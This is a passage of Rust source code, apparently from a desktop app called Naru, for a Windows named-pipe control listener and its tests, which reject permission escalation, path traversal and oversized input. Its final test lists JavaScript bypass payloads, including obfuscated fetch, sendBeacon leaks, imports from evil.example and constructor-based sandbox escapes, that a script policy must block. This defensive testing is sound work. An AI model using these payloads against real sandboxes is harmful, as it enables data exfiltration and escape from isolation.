            body.push(b'\n');
        }
        if write_all(pipe, shutdown, Instant::now() + ACK_WAIT, &body).is_ok() {
            // DisconnectNamedPipe can discard unread bytes. Wait for the peer
            // to close after consuming its reply, with a deadline for bad peers.
            let _ = read(pipe, shutdown, Instant::now() + ACK_WAIT, &mut [0u8; 1]);
        }
    }
}

fn listen<H, D>(pipe: OwnedHandle, shutdown: Arc<OwnedHandle>, handlers: HandlerPair<H, D>)
where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + 'static,
{
    let slot = Arc::new(Mutex::new(Some(handlers)));
    let pipe = raw(&pipe);
    let shutdown = Some(raw(&shutdown));
    loop {
        match operation(pipe, shutdown, None, |op| unsafe {
            ConnectNamedPipe(pipe, Some(op))
        }) {
            Ok(_) => serve_peer(pipe, shutdown, &slot),
            Err(error) if error.raw_os_error() == Some(ERROR_NO_DATA.0 as i32) => {}
            Err(_) => return,
        }
        if let Err(error) = unsafe { DisconnectNamedPipe(pipe) } {
            if error.code() != ERROR_PIPE_NOT_CONNECTED.to_hresult() {
                return;
            }
        }
    }
}

fn serve_peer<H, D>(
    pipe: HANDLE,
    shutdown: Option<HANDLE>,
    slot: &Arc<Mutex<Option<HandlerPair<H, D>>>>,
) where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + 'static,
{
    let reply = match read_line(
        pipe,
        shutdown,
        Instant::now() + REQUEST_WAIT,
        DEV_REQUEST_LIMIT,
    ) {
        Ok(frame) => match parse_wire_request(&frame) {
            Some((WireRequest::Legacy(action), id)) => dispatch_legacy(slot, action, id, shutdown),
            Some((WireRequest::Dev(command), id)) => dispatch_dev(slot, command, id, shutdown),
            None => Reply::reject(BAD_REQUEST),
        },
        Err(error) if error.kind() == io::ErrorKind::InvalidData => Reply::reject(BAD_REQUEST),
        Err(_) => return,
    };
    if let Ok(mut body) = serde_json::to_vec(&reply) {
        body.push(b'\n');
        if body.len() > DEV_REPLY_LIMIT {
            body = r#"{"status":"rejected","error":"프로필 제어 응답이 크기 상한을 초과했습니다."}"#
                .as_bytes()
                .to_vec();
            body.push(b'\n');
        }
        if write_all(pipe, shutdown, Instant::now() + ACK_WAIT, &body).is_ok() {
            // DisconnectNamedPipe can discard unread bytes. Wait for the peer
            // to close after consuming its reply, with a deadline for bad peers.
            let _ = read(pipe, shutdown, Instant::now() + ACK_WAIT, &mut [0u8; 1]);
        }
    }
}

// Each request slot holds one value, so a poisoned lock still gives us the
// authoritative state. The callback always runs outside these locks.
fn lock_slot<T>(slot: &Mutex<Option<T>>) -> MutexGuard<'_, Option<T>> {
    slot.lock().unwrap_or_else(|error| error.into_inner())
}

fn dispatch_legacy<H, D>(
    slot: &Arc<Mutex<Option<HandlerPair<H, D>>>>,
    action: ControlAction,
    id: &str,
    shutdown: Option<HANDLE>,
) -> Reply
where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + 'static,
{
    if is_stopping(shutdown) {
        return Reply::reject("나루의 대화 제어 수신기가 종료 중입니다.");
    }
    let Ok(done) = event() else {
        return Reply::reject(BUSY);
    };
    let done = Arc::new(done);
    let result = Arc::new(Mutex::new(None));
    let worker_done = Arc::clone(&done);
    let worker_result = Arc::clone(&result);
    let worker_slot = Arc::clone(slot);
    let id = id.to_owned();
    // The slot is empty until the callback returns. After a timeout, a later
    // client receives a busy response instead of starting another worker.
    let mut available = lock_slot(slot);
    let Some(handlers) = available.take() else {
        return Reply::reject(BUSY);
    };
    let handler_deadline = Instant::now() + HANDLER_WAIT + action.preparation_budget();
    let assigned = Arc::new(Mutex::new(Some(handlers)));
    let worker_handler = Arc::clone(&assigned);
    let started = thread::Builder::new()
        .name("naru-profile-control-request".into())
        .spawn(move || {
            let handlers = lock_slot(&worker_handler).take();
            if let Some(handlers) = handlers {
                let success = Reply::success(&action);
                // The callback may have applied the command before unwinding.
                // Return an unknown outcome and keep the listener available.
                let reply = match catch_unwind(AssertUnwindSafe(|| (handlers.legacy)(action, &id)))
                {
                    Ok(Ok(())) => success,
                    Ok(Err(error)) => Reply::reject(&error),
                    Err(_) => Reply::Unknown,
                };
                *lock_slot(&worker_slot) = Some(handlers);
                *lock_slot(&worker_result) = Some(reply);
            }
            unsafe {
                let _ = SetEvent(raw(&worker_done));
            }
        });
    if started.is_err() {
        *available = lock_slot(&assigned).take();
        return Reply::reject("대화 제어 요청을 처리하는 작업을 시작할 수 없습니다.");
    }
    drop(available);
    if wait(raw(&done), shutdown, Some(handler_deadline)).is_err() {
        return Reply::Unknown;
    }
    let reply = lock_slot(&result).take();
    reply.unwrap_or(Reply::Unknown)
}

fn dispatch_dev<H, D>(
    slot: &Arc<Mutex<Option<HandlerPair<H, D>>>>,
    command: PipeCommand,
    id: &str,
    shutdown: Option<HANDLE>,
) -> Reply
where
    H: Fn(ControlAction, &str) -> Result<(), String> + Send + 'static,
    D: Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + 'static,
{
    if is_stopping(shutdown) {
        return Reply::reject("나루의 대화 제어 수신기가 종료 중입니다.");
    }
    let Ok(done) = event() else {
        return Reply::reject(BUSY);
    };
    let done = Arc::new(done);
    let result = Arc::new(Mutex::new(None));
    let worker_done = Arc::clone(&done);
    let worker_result = Arc::clone(&result);
    let worker_slot = Arc::clone(slot);
    let id = id.to_owned();
    let mut available = lock_slot(slot);
    let Some(handlers) = available.take() else {
        return Reply::reject(BUSY);
    };
    let handler_deadline = Instant::now() + HANDLER_WAIT + command.handler_budget();
    let assigned = Arc::new(Mutex::new(Some(handlers)));
    let worker_handler = Arc::clone(&assigned);
    let started = thread::Builder::new()
        .name("naru-profile-control-dev".into())
        .spawn(move || {
            let handlers = lock_slot(&worker_handler).take();
            if let Some(handlers) = handlers {
                let reply = match &handlers.dev {
                    Some(dev) => match catch_unwind(AssertUnwindSafe(|| dev(command, &id))) {
                        Ok(Ok(reply)) => Reply::from_pipe_reply(reply),
                        Ok(Err(error)) => Reply::reject(&error),
                        Err(_) => Reply::Unknown,
                    },
                    None => match command {
                        // A legacy listener without a dedicated dev handler can still stop an active session.
                        PipeCommand::ExecCancel { .. } => {
                            match catch_unwind(AssertUnwindSafe(|| {
                                (handlers.legacy)(ControlAction::Stop, &id)
                            })) {
                                Ok(Ok(())) => Reply::ExecCancelled,
                                Ok(Err(error)) => Reply::reject(&error),
                                Err(_) => Reply::Unknown,
                            }
                        }
                        _ => Reply::reject(UNWIRED_DEV_ACTION),
                    },
                };
                *lock_slot(&worker_slot) = Some(handlers);
                *lock_slot(&worker_result) = Some(reply);
            }
            unsafe {
                let _ = SetEvent(raw(&worker_done));
            }
        });
    if started.is_err() {
        *available = lock_slot(&assigned).take();
        return Reply::reject("대화 제어 요청을 처리하는 작업을 시작할 수 없습니다.");
    }
    drop(available);
    if wait(raw(&done), shutdown, Some(handler_deadline)).is_err() {
        return Reply::Unknown;
    }
    let reply = lock_slot(&result).take();
    reply.unwrap_or(Reply::Unknown)
}

#[cfg(test)]
fn dispatch<H: Fn(ControlAction, &str) -> Result<(), String> + Send + 'static>(
    slot: &Arc<Mutex<Option<H>>>,
    action: ControlAction,
    id: &str,
    shutdown: Option<HANDLE>,
) -> Reply {
    let was_poisoned = slot.is_poisoned();
    let taken = lock_slot(slot).take();
    let pair_slot = Arc::new(Mutex::new(taken.map(|legacy| HandlerPair {
        legacy,
        dev: None::<fn(PipeCommand, &str) -> Result<PipeReply, String>>,
    })));
    if was_poisoned {
        let ps = Arc::clone(&pair_slot);
        let _ = catch_unwind(move || {
            let _g = ps.lock().unwrap();
            panic!("propagate poison");
        });
    }
    let reply = dispatch_legacy(&pair_slot, action, id, shutdown);
    if let Some(pair) = lock_slot(&pair_slot).take() {
        *lock_slot(slot) = Some(pair.legacy);
    }
    reply
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const ID: &str = "12345678-1234-4abc-8def-1234567890ab";

    #[test]
    fn poisoned_handler_slot_preserves_the_handler_for_later_requests() {
        let slot = Arc::new(Mutex::new(Some(|_, _: &str| Ok(()))));
        let _ = catch_unwind(|| {
            let _held = slot.lock().unwrap();
            panic!("interrupt with the slot locked");
        });
        assert!(slot.is_poisoned());
        for action in [ControlAction::Stop, ControlAction::Restore] {
            assert!(dispatch(&slot, action.clone(), ID, None)
                .confirm(&action)
                .is_ok());
        }
    }

    #[test]
    fn handler_panic_returns_unknown_and_releases_the_slot_for_the_next_command() {
        let slot = Arc::new(Mutex::new(Some(|action, _: &str| {
            if action == ControlAction::Stop {
                panic!("interrupted handler");
            }
            Ok(())
        })));
        assert!(matches!(
            dispatch(&slot, ControlAction::Stop, ID, None),
            Reply::Unknown
        ));
        assert!(dispatch(&slot, ControlAction::Archive, ID, None)
            .confirm(&ControlAction::Archive)
            .is_ok());
    }

    #[test]
    fn routine_control_frames_require_a_routine_id_and_a_matching_reply() {
        const ROUTINE: &str = "r_00000000000040008000000000000001";
        for (action, reply) in [
            (
                ControlAction::RoutinePause,
                br#"{"status":"routine_paused"}"#.as_slice(),
            ),
            (
                ControlAction::RoutineResume,
                br#"{"status":"routine_resumed"}"#.as_slice(),
            ),
        ] {
            let frame = format!("{} {ROUTINE}", action.verb());
            assert_eq!(
                parse_request(frame.as_bytes()),
                Some((action.clone(), ROUTINE))
            );
            assert_eq!(
                encode_request(&action, ROUTINE).unwrap(),
                format!("{frame}\n").as_bytes()
            );
            assert_eq!(serde_json::to_vec(&Reply::success(&action)).unwrap(), reply);
            assert!(serde_json::from_slice::<Reply>(reply)
                .unwrap()
                .confirm(&action)
                .is_ok());
            assert!(encode_request(&action, ID).is_err());
            assert!(parse_request(format!("{} {ID}", action.verb()).as_bytes()).is_none());
            assert!(parse_request(format!("{frame} {{}}").as_bytes()).is_none());
        }
        assert!(encode_request(&ControlAction::Archive, ROUTINE).is_err());
        assert!(Reply::RoutinePaused.confirm(&ControlAction::RoutineResume).is_err());
        assert!(Reply::RoutineResumed.confirm(&ControlAction::RoutinePause).is_err());
    }

    #[test]
    fn wire_protocol_limits_actions_and_keeps_the_original_stop_acknowledgment() {
        for (action, response) in [
            (ControlAction::Stop, br#"{"status":"stopped"}"#.as_slice()),
            (
                ControlAction::Archive,
                br#"{"status":"archived"}"#.as_slice(),
            ),
            (
                ControlAction::Restore,
                br#"{"status":"restored"}"#.as_slice(),
            ),
            (ControlAction::Delete, br#"{"status":"deleted"}"#.as_slice()),
        ] {
            let frame = format!("{} {ID}", action.verb());
            assert_eq!(parse_request(frame.as_bytes()), Some((action.clone(), ID)));
            assert_eq!(
                encode_request(&action, ID).unwrap(),
                format!("{frame}\n").as_bytes()
            );
            assert_eq!(
                serde_json::to_vec(&Reply::success(&action)).unwrap(),
                response
            );
            assert!(serde_json::from_slice::<Reply>(response)
                .unwrap()
                .confirm(&action)
                .is_ok());
        }
        assert!(Reply::Stopped.confirm(&ControlAction::Archive).is_err());
        assert_eq!(
            Reply::Archived.confirm(&ControlAction::Delete),
            Err(ControlAction::Delete.unknown().into())
        );
        assert!(Reply::Deleted.confirm(&ControlAction::Restore).is_err());

        let edit = ControlAction::QueueEdit {
            timestamp: 19,
            text: "첫 줄\n둘째 줄 \"큰따옴표\"\\ 끝".into(),
        };
        let remove = ControlAction::QueueRemove { timestamp: 20 };
        let send_now = ControlAction::QueueSendNow { timestamp: 21 };
        let move_before = ControlAction::QueueMove {
            timestamp: 22,
            before_timestamp: Some(23),
        };
        let move_to_end = ControlAction::QueueMove {
            timestamp: 23,
            before_timestamp: None,
        };
        assert!(!format!("{edit:?}").contains("첫 줄"));
        for (action, response) in [
            (&edit, br#"{"status":"queue_edited"}"#.as_slice()),
            (&remove, br#"{"status":"queue_removed"}"#.as_slice()),
            (&send_now, br#"{"status":"queue_sent_now"}"#.as_slice()),
            (&move_before, br#"{"status":"queue_moved"}"#.as_slice()),
            (&move_to_end, br#"{"status":"queue_moved"}"#.as_slice()),
        ] {
            let frame = encode_request(action, ID).unwrap();
            assert_eq!(frame.iter().filter(|&&byte| byte == b'\n').count(), 1);
            assert_eq!(
                parse_request(frame.strip_suffix(b"\n").unwrap()),
                Some((action.clone(), ID))
            );
            assert_eq!(
                serde_json::to_vec(&Reply::success(action)).unwrap(),
                response
            );
            assert!(serde_json::from_slice::<Reply>(response)
                .unwrap()
                .confirm(action)
                .is_ok());
        }
        assert_eq!(
            Reply::QueueRemoved.confirm(&edit),
            Err(edit.unknown().into())
        );
        assert_eq!(
            Reply::QueueEdited.confirm(&remove),
            Err(remove.unknown().into())
        );
        assert_eq!(
            Reply::QueueMoved.confirm(&send_now),
            Err(send_now.unknown().into())
        );
        assert_eq!(
            Reply::QueueSentNow.confirm(&move_to_end),
            Err(move_to_end.unknown().into())
        );
        assert_eq!(
            encode_request(&move_to_end, ID).unwrap(),
            format!("queue_move {ID} {{\"timestamp\":23,\"before_timestamp\":null}}\n").as_bytes()
        );
        for frame in [
            format!("start {ID}"),
            format!("stop {ID} extra"),
            format!("stop {}", ID.to_uppercase()),
            format!("archive  {ID}"),
            format!("restore {ID}\r"),
            format!("delete {ID} extra"),
            format!("delete {}", ID.to_uppercase()),
            "delete ../workspace.json".into(),
            "archive 12345678-1234-5abc-8def-1234567890ab".into(),
            format!(r#"queue_edit {ID} {{"timestamp":1,"text":" \n "}}"#),
            format!(r#"queue_edit {ID} {{"timestamp":1}}"#),
            format!(r#"queue_edit {ID} {{"timestamp":1,"text":"yes","unknown":true}}"#),
            format!(r#"queue_remove {ID} {{"timestamp":1,"timestamp":2}}"#),
            format!(r#"queue_remove {ID} {{"timestamp":1.5}}"#),
            format!(r#"queue_remove {ID} {{"timestamp":9223372036854775808}}"#),
            format!(r#"queue_remove {ID} [1]"#),
            format!(r#"queue_send_now {ID} {{}}"#),
            format!(r#"queue_send_now {ID} {{"timestamp":1,"before_timestamp":null}}"#),
            format!(r#"queue_move {ID} {{"timestamp":1}}"#),
            format!(r#"queue_move {ID} {{"timestamp":1,"before_timestmp":null}}"#),
            format!(r#"queue_move {ID} {{"timestamp":1,"before_timestamp":"2"}}"#),
            format!(
                r#"queue_move {ID} {{"timestamp":1,"before_timestamp":null,"before_timestamp":2}}"#
            ),
        ] {
            assert!(parse_request(frame.as_bytes()).is_none(), "{frame}");
        }
    }

    #[test]
    fn queue_frame_limit_allows_maximum_escaped_text_and_rejects_oversized_messages() {
        let text = "\0".repeat(MAX_MESSAGE_CHARS);
        let action = ControlAction::QueueEdit {
            timestamp: i64::MIN,
            text,
        };
        let encoded = encode_request(&action, ID).unwrap();
        assert!(encoded.len() > MAX_MESSAGE_CHARS * 6);
        assert!(encoded.len() <= REQUEST_LIMIT);
        let (decoded, id) = parse_request(encoded.strip_suffix(b"\n").unwrap()).unwrap();
        assert_eq!(id, ID);
        assert_eq!(decoded, action);

        let oversized = "가".repeat(MAX_MESSAGE_CHARS + 1);
        let frame = format!(r#"queue_edit {ID} {{"timestamp":1,"text":"{oversized}"}}"#);
        assert!(frame.len() < REQUEST_LIMIT);
        assert!(parse_request(frame.as_bytes()).is_none());
        assert_eq!(
            request_queue_edit(Path::new(""), ID, 1, &oversized, || panic!("invalid text")),
            Err(BAD_QUEUE_TEXT.into())
        );
    }

    #[test]
    fn send_message_wire_accepts_only_text_and_requires_its_own_acknowledgment() {
        let action = ControlAction::SendMessage {
            text: "첫 줄\n둘째 줄".into(),
        };
        assert_eq!(format!("{action:?}"), "send_message");
        let frame = encode_request(&action, ID).unwrap();
        assert_eq!(
            frame,
            format!("send_message {ID} {{\"text\":\"첫 줄\\n둘째 줄\"}}\n").as_bytes()
        );
        assert_eq!(
            parse_request(frame.strip_suffix(b"\n").unwrap()),
            Some((action.clone(), ID))
        );
        let ack = br#"{"status":"message_accepted"}"#.as_slice();
        assert_eq!(serde_json::to_vec(&Reply::success(&action)).unwrap(), ack);
        assert!(serde_json::from_slice::<Reply>(ack)
            .unwrap()
            .confirm(&action)
            .is_ok());
        assert_eq!(
            Reply::QueueSentNow.confirm(&action),
            Err(action.unknown().into())
        );
        assert!(Reply::MessageAccepted
            .confirm(&ControlAction::Stop)
            .is_err());

        for payload in [
            "",
            "{}",
            r#"["message"]"#,
            r#"{"text":12}"#,
            r#"{"text":" \n "}"#,
            r#"{"text":"message","text":"duplicate"}"#,
            r#"{"text":"message","provider":"override"}"#,
            r#"{"text":"message","tools":[]}"#,
        ] {
            assert!(parse_request(format!("send_message {ID} {payload}").as_bytes()).is_none());
        }
        let oversized = "가".repeat(MAX_MESSAGE_CHARS + 1);
        assert!(
            parse_request(format!(r#"send_message {ID} {{"text":"{oversized}"}}"#).as_bytes())
                .is_none()
        );
        for text in [" \r\n", &oversized] {
            assert_eq!(
                request_send_message(Path::new(""), ID, text, || panic!("invalid text")),
                Err(BAD_MESSAGE_TEXT.into())
            );
        }
    }

    #[test]
    fn archive_starts_once_for_a_missing_listener_and_never_starts_when_it_is_busy() {
        let profile = std::env::temp_dir().join(format!("naru-profile-control-{}", Uuid::new_v4()));
        std::fs::create_dir(&profile).unwrap();
        let (received, calls) = std::sync::mpsc::channel();
        let mut starter = None;
        request_archive(&profile, ID, true, || {
            let profile = profile.clone();
            starter = Some(thread::spawn(move || {
                // Make the first startup probe occur before the pipe exists.
                thread::sleep(STARTUP_RETRY + STARTUP_RETRY);
                serve(&profile, move |action, id| {
                    received
                        .send((action, id.to_owned()))
                        .map_err(|error| error.to_string())
                })
            }));
            Ok(())
        })
        .unwrap();
        let server = starter.unwrap().join().unwrap().unwrap();
        assert_eq!(
            calls.try_recv().unwrap(),
            (ControlAction::Archive, ID.to_owned())
        );

        request_archive(&profile, ID, false, || panic!("the listener is running")).unwrap();
        assert_eq!(
            calls.try_recv().unwrap(),
            (ControlAction::Restore, ID.to_owned())
        );
        let occupied = Endpoint::of(&profile)
            .unwrap()
            .connect(Instant::now() + CONNECTION_WAIT);
        let occupied = occupied.unwrap_or_else(|_| panic!("failed to occupy the listener"));
        let error =
            request_archive(&profile, ID, true, || panic!("the listener is busy")).unwrap_err();
        assert_eq!(error, BUSY);
        assert!(calls.try_recv().is_err());

        drop(occupied);
        drop(server);
        std::fs::remove_dir(&profile).unwrap();
    }

    #[test]
    fn endpoint_merges_profile_case_aliases_and_separates_directories() {
        let temp = std::env::temp_dir().join(format!("naru-profile-control-{}", Uuid::new_v4()));
        std::fs::create_dir(&temp).unwrap();
        let profile = temp.join("test-Profile");
        let other = temp.join("other-Profile");
        std::fs::create_dir(&profile).unwrap();
        std::fs::create_dir(&other).unwrap();
        let name = Endpoint::of(&profile).unwrap().name;
        let alias = Endpoint::of(&temp.join("TEST-PROFILE")).unwrap().name;
        let different = Endpoint::of(&other).unwrap().name;
        std::fs::remove_dir(&profile).unwrap();
        std::fs::remove_dir(&other).unwrap();
        std::fs::remove_dir(&temp).unwrap();
        assert_eq!(name, alias);
        assert_ne!(name, different);
    }

    #[test]
    fn dev_pipe_commands_round_trip_and_reject_privilege_escalation_or_bad_bounds() {
        let legacy = format!(r#"exec_start {ID} {{"prompt":"hi","permission_mode":"guard"}}"#);
        assert!(matches!(
            parse_wire_request(legacy.as_bytes()),
            Some((
                WireRequest::Dev(PipeCommand::ExecStart {
                    source: crate::ai_workspace::ExecSource::Cli,
                    ..
                }),
                _
            ))
        ));
        for source in [r#""external""#, "null"] {
            let wire = format!(
                r#"exec_start {ID} {{"prompt":"hi","permission_mode":"guard","source":{source}}}"#
            );
            assert!(parse_wire_request(wire.as_bytes()).is_none());
        }
        let commands = [
            PipeCommand::ExecStart {
                source: crate::ai_workspace::ExecSource::Cli,
                session_id: Some(ID.into()),
                project_id: None,
                provider: Some("openai-codex".into()),
                model: Some("gpt-5.4".into()),
                prompt: "상태 확인해 줘".into(),
                permission_mode: "read-only".into(),
            },
            PipeCommand::ExecCancel {
                run_id: Some("run_1".into()),
            },
            PipeCommand::ExecPoll {
                run_id: "run_1".into(),
                after_seq: 4,
            },
            PipeCommand::ReplEval {
                profile_id: "default".into(),
                binding_id: Some("bind_1".into()),
                script: "1 + 2".into(),
                timeout_ms: 120_000,
                reset_context: false,
            },
            PipeCommand::ReplReset {
                profile_id: "default".into(),
                binding_id: Some("bind_1".into()),
            },
        ];

        for cmd in &commands {
            assert!(!format!("{cmd:?}").contains("상태 확인"));
            assert!(!format!("{cmd:?}").contains("1 + 2"));
            let encoded = encode_pipe_command(cmd, ID).unwrap();
            let stripped = encoded.strip_suffix(b"\n").unwrap();
            assert_eq!(
                parse_wire_request(stripped),
                Some((WireRequest::Dev(cmd.clone()), ID))
            );
        }

        // Fail-closed security rejections: privilege escalation (`full-access`), oversized scripts,
        // >120s REPL timeout, NUL bytes, non-v4 UUIDs, and unknown JSON fields.
        let escalated = PipeCommand::ExecStart {
            source: crate::ai_workspace::ExecSource::Cli,
            session_id: None,
            project_id: None,
            provider: None,
            model: None,
            prompt: "위험 실행".into(),
            permission_mode: "full-access".into(),
        };
        assert!(encode_pipe_command(&escalated, ID).is_err());

        let too_big_script = PipeCommand::ReplEval {
            profile_id: "default".into(),
            binding_id: None,
            script: "a".repeat(MAX_REPL_SCRIPT_BYTES + 1),
            timeout_ms: 5_000,
            reset_context: false,
        };
        assert!(encode_pipe_command(&too_big_script, ID).is_err());

        let excessive_timeout = PipeCommand::ReplEval {
            profile_id: "default".into(),
            binding_id: None,
            script: "1+1".into(),
            timeout_ms: MAX_REPL_TIMEOUT_MS + 1,
            reset_context: false,
        };
        assert!(encode_pipe_command(&excessive_timeout, ID).is_err());

        for bad in [
            format!(r#"exec_start {ID} {{"prompt":"hi","permission_mode":"full-access"}}"#),
            format!(r#"exec_start {ID} {{"prompt":"hi","permission_mode":"guard","extra":1}}"#),
            format!(
                r#"repl_eval {ID} {{"profile_id":"../escape","script":"1","timeout_ms":1000,"reset_context":false}}"#
            ),
            format!(
                r#"repl_eval {ID} {{"profile_id":"default","script":"1","timeout_ms":120001,"reset_context":false}}"#
            ),
            format!(
                r#"repl_eval {ID} {{"profile_id":"default","script":"   ","timeout_ms":1000,"reset_context":false}}"#
            ),
            r#"exec_poll not-a-uuid {"run_id":"r1","after_seq":0}"#.to_owned(),
        ] {
            assert!(parse_wire_request(bad.as_bytes()).is_none(), "{bad}");
        }
    }

    #[test]
    fn named_pipe_enforces_protected_current_user_only_dacl_and_serves_exec_and_repl() {
        let profile = std::env::temp_dir().join(format!("naru-pipe-dacl-{}", Uuid::new_v4()));
        std::fs::create_dir(&profile).unwrap();

        let endpoint = Endpoint::of(&profile).unwrap();
        let raw_listener = endpoint.listen().unwrap();
        let audit = audit_pipe_dacl(&raw_listener).unwrap();
        assert_eq!(audit.owner_sid, endpoint.sid);
        assert!(audit.dacl_protected);
        assert_eq!(audit.unexpected_aces, 0);
        assert_eq!(audit.allowed_sids, vec![endpoint.sid.clone()]);
        drop(raw_listener);

        let server = serve_with_dev(
            &profile,
            |_, _| Ok(()),
            |cmd, id| match cmd {
                PipeCommand::ExecStart { session_id, .. } => Ok(PipeReply::ExecStarted(
                    ExecStartReply {
                        session_id: session_id.unwrap_or_else(|| id.to_owned()),
                        run_id: "run_42".into(),
                        turn_id: "turn_42".into(),
                        resumed: true,
                    },
                )),
                PipeCommand::ExecPoll { after_seq, .. } => Ok(PipeReply::ExecPolled(
                    ExecPollReply {
                        events: vec![json!({"event":"delta","seq":after_seq + 1,"text":"안녕"})],
                        done: true,
                    },
                )),
                PipeCommand::ExecCancel { .. } => Ok(PipeReply::ExecCancelled),
                PipeCommand::ReplEval {
                    profile_id,
                    binding_id,
                    reset_context,
                    ..
                } => Ok(PipeReply::ReplEvaluated(ReplEvalReply {
                    ok: true,
                    binding_id: binding_id.unwrap_or_else(|| id.to_owned()),
                    profile_id,
                    context_reset: reset_context,
                    stdout: "3\n".into(),
                    value: Some(json!(3)),
                    artifacts: Vec::new(),
                    error: None,
                    timed_out: false,
                })),
                PipeCommand::ReplReset {
                    profile_id,
                    binding_id,
                } => Ok(PipeReply::ReplResetDone(ReplResetReply {
                    binding_id,
                    profile_id,
                    context_reset: true,
                })),
            },
        )
        .unwrap();

        let started = request_exec_start(
            &profile,
            ID,
            PipeCommand::ExecStart {
                source: crate::ai_workspace::ExecSource::Cli,
                session_id: Some(ID.into()),
                project_id: None,
                provider: None,
                model: None,
                prompt: "질문".into(),
                permission_mode: "guard".into(),
            },
            || panic!("listener already running"),
        )
        .unwrap();
        assert_eq!(started.session_id, ID);
        assert_eq!(started.run_id, "run_42");
        assert!(started.resumed);

        let polled = request_exec_poll(
            &profile,
            ID,
            "run_42",
            0,
            Instant::now() + Duration::from_secs(3),
        )
        .unwrap();
        assert!(polled.done);
        assert_eq!(polled.events.len(), 1);

        request_exec_cancel(&profile, ID, Some("run_42")).unwrap();

        let eval = request_repl_eval(
            &profile,
            ID,
            PipeCommand::ReplEval {
                profile_id: "default".into(),
                binding_id: Some("bind_1".into()),
                script: "1 + 2".into(),
                timeout_ms: 5_000,
                reset_context: true,
            },
            || panic!("listener already running"),
        )
        .unwrap();
        assert!(eval.ok);
        assert!(eval.context_reset);
        assert_eq!(eval.value, Some(json!(3)));

        let reset = request_repl_reset(&profile, ID, "default", Some("bind_1")).unwrap();
        assert!(reset.context_reset);

        drop(server);
        std::fs::remove_dir(&profile).unwrap();
    }

    #[test]
    fn legacy_listener_routes_exec_cancel_to_stop_and_cleanly_rejects_unwired_repl() {
        let profile = std::env::temp_dir().join(format!("naru-pipe-legacy-{}", Uuid::new_v4()));
        std::fs::create_dir(&profile).unwrap();
        let (tx, rx) = std::sync::mpsc::channel();
        let server = serve(&profile, move |action, id| {
            tx.send((action, id.to_owned())).unwrap();
            Ok(())
        })
        .unwrap();

        request_exec_cancel(&profile, ID, Some("run_9")).unwrap();
        assert_eq!(rx.try_recv().unwrap(), (ControlAction::Stop, ID.to_owned()));

        let err = request_repl_eval(
            &profile,
            ID,
            PipeCommand::ReplEval {
                profile_id: "default".into(),
                binding_id: None,
                script: "1 + 1".into(),
                timeout_ms: 1_000,
                reset_context: false,
            },
            || panic!("listener already running"),
        )
        .unwrap_err();
        assert!(err.contains("확장 CLI 실행/REPL"));

        drop(server);
        std::fs::remove_dir(&profile).unwrap();
    }

    #[test]
    fn d3_script_policy_blocks_bypass_variants_on_both_client_and_server_wire() {
        for benign in [
            "1 + 2 * 3",
            "globalThis.counter = (globalThis.counter || 0) + 1",
            "const note = 'fetching local metrics'; note.toUpperCase()",
            "`sum=${10 + 32}`",
            "// fetch('http://127.0.0.1') inside comment\nMath.max(3, 9)",
            "/* new WebSocket('ws://127.0.0.1') */ ({ ok: true })",
            "const o = { f() { return this; } }; o.f();",
            "const o2 = { add(a, b) { this.sum = a + b; return this; } }; o2.add(1, 2);",
            "function foo() { return this; } foo();",
            "function* gen() { yield this; } gen();",
            "class C { m() { return this; } } new C().m();",
            r#"/'/.test("a'b")"#,
            r#"/[/'"]/.test("x")"#,
            "const x = 10 / 2; const y = (a + b) / 4;",
            "Object.keys({ a: 1 }).length",
        ] {
            assert!(
                check_d3_isolated_script_policy(benign).is_ok(),
                "rejected benign script: {benign}"
            );
        }

        for attack in [
            r#"window.fetch("http://127.0.0.1:8080")"#,
            r#"globalThis.fetch("http://127.0.0.1:8080")"#,
            r#"self.fetch("http://127.0.0.1:8080")"#,
            r#"globalThis["fetch"]("http://127.0.0.1:8080")"#,
            r#"window["\x66etch"]("http://127.0.0.1:8080")"#,
            r#"window["fe" + "tch"]("http://127.0.0.1:8080")"#,
            r#"const g = globalThis; g["fe" + "tch"]("http://127.0.0.1:8080")"#,
            r#"const f = fetch; f("http://127.0.0.1:8080")"#,
            r#"fetch?.("http://127.0.0.1:8080")"#,
            r#"fetch/* bypass */("http://127.0.0.1:8080")"#,
            "fetch`http://127.0.0.1:8080`",
            r#"fe\u0074ch("http://127.0.0.1:8080")"#,
            r#"import x from "https://evil.example/mod.js""#,
            r#"navigator.sendBeacon("http://127.0.0.1:8080", "leak")"#,
            r#"new window.WebSocket("ws://127.0.0.1:9222")"#,
            r#"new Worker("blob:1234")"#,
            r#"importScripts("http://127.0.0.1/a.js")"#,
            r#"new RTCPeerConnection()"#,
            r#"new WebTransport("https://127.0.0.1:4433")"#,
            r#"(() => {}).constructor("return 1")()"#,
            "`${fetch('http://127.0.0.1')}`",
            r#"/'/; fetch("http://127.0.0.1:8080"); // '"#,
            r#"/"/; new WebSocket("ws://127.0.0.1:9222"); // ""#,
            "/`/; import(\"https://evil.example/a.js\"); // `",
            r#"if (1) /'/; fetch("http://127.0.0.1"); // '"#,
            r#"if (1) {} /'/; fetch("http://127.0.0.1"); // '"#,
            "debugger\n/'/; fetch(\"http://127.0.0.1\"); // '",
            "async function* g(xs) { for await (const x of xs) /'/; fetch(\"http://127.0.0.1\"); // ' }",
            r#"Object["get"+"PrototypeOf"](()=>0)["con"+"structor"]("return fe"+"tch")()("http://127.0.0.1")"#,
            r#"globalThis.setTimeout("fe"+"tch('http://127.0.0.1')", 0)"#,
            r#"setInterval("1", 10)"#,
            r#"document.defaultView["fe"+"tch"]("http://127.0.0.1")"#,
            r#"new Image().src = "http://127.0.0.1/leak""#,
            r#"location.href = "https://evil.example""#,
            r#"this["fe"+"tch"]("http://127.0.0.1")"#,
            "const g = this;",
            "{ const g = this; }",
        ] {
            assert!(
                check_d3_isolated_script_policy(attack).is_err(),
                "accepted bypass script: {attack}"
            );
            let wire_payload = json!({
                "profile_id": "default",
                "script": attack,
                "timeout_ms": 5000,
                "reset_context": false,
            });
            let wire = format!("repl_eval {ID} {wire_payload}");
            assert!(
                parse_wire_request(wire.as_bytes()).is_none(),
